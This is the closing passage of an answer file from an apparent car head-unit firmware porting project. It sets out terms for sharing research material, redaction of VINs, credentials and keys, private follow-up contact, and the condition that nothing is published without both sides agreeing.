Answer: Proposed terms for anything I share, subject to the 08 owner's approval: private, non-public research and port-reference use only; no redistribution, resale or commercial use; attribution to the 08 project/operator; provided "as is" with no warranty; no rights granted in proprietary BMW/Marelli firmware beyond what the owner may lawfully provide. The HFS+ tooling may inform a 26 port, but the 26 build must be regenerated with 26 symbols and bench-validated, not treated as a copy of a working shell. Required redactions: VIN, serial numbers, personal data, credentials, tokens/keys and password material. Root passwords/private keys are not shareable at all. A sanitized bundle can be prepared with owner approval.
Evidence / files: this file; no share is made by this answer file alone.
Unit / firmware / date tested: not a technical test.
Test status: not tested.
Confidence: high for my proposed terms; owner approval may add conditions.

### CO-03 [P2][ANY]
Answer: Yes, I am willing to answer follow-up questions through the same private channel. Turnaround: a few days, subject to owner availability; no fixed SLA and no promise of new car tests. The owner of the 08 car is the decision-maker; I am the technical point of contact for the answers I gave here. If someone else takes over the 08 work, that should be stated explicitly.
Evidence / files: this file.
Unit / firmware / date tested: not a technical test.
Test status: not tested.
Confidence: high.

### CO-04 [P1][ANY]
Answer: Agreed: all of this stays private until both sides explicitly agree to publish. I can ask the 08 owner and coordinate with them through this channel, with consent. I cannot authorize or broker contact with cemck; that should be handled by XanderSDK33/the 26 project. No public post from me. If we later consider publishing, I will provide a sanitized version only after owner approval.
Evidence / files: this file; no public post made.
Unit / firmware / date tested: not a technical test.
Test status: not tested.
Confidence: high.

---

Count: 72 question IDs answered across 9 sections, in the original order. Nothing in this file authorizes a destructive test, a flash/coding write, or public disclosure. Correction requests are welcome, especially where a claim above is inferred rather than captured directly.
